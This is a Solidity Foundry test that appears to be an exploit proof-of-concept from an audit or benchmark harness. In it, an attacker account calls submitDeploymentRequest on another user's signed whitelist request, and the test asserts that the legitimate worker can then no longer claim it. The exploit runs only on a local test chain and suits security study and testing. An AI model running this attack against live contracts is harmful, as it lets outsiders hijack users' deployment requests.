// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L06_r1 is ExhibitHarness {
    bytes4 constant SUBMIT_DEPLOYMENT = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk1 = 0xA11CE;
        uint256 pk2 = 0xB0B;
        address user1 = vm.addr(pk1);
        address user2 = vm.addr(pk2);

        nft.mint(user1, 1);
        nft.mint(user2, 2);
        blueprint.addWhitelistAddress(user1);
        blueprint.addWhitelistAddress(user2);

        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 req1 = _createWhitelistRequest(pk1, p1, prop, url, 1);
        bytes32 req2 = _createWhitelistRequest(pk2, p2, prop, url, 2);

        address worker = address(0x1234);
        address attacker = vm.addr(0xBEEF);
        _victim(user1);
        _victim(user2);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(worker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSelector(SUBMIT_DEPLOYMENT, p1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, req2);

        vm.prank(worker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSelector(SUBMIT_DEPLOYMENT, p2, req2)
        );
        assertFalse(okAfter, "legit worker still able to claim after attacker grabbed request");
    }

    function _createWhitelistRequest(
        uint256 pk,
        bytes32 projectId,
        string memory prop,
        string memory url,
        uint256 tokenId
    ) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return blueprint.createAgentWithWhitelistUsersWithSig(
            projectId, prop, address(0), url, tokenId, abi.encodePacked(r, s, v)
        );
    }
}
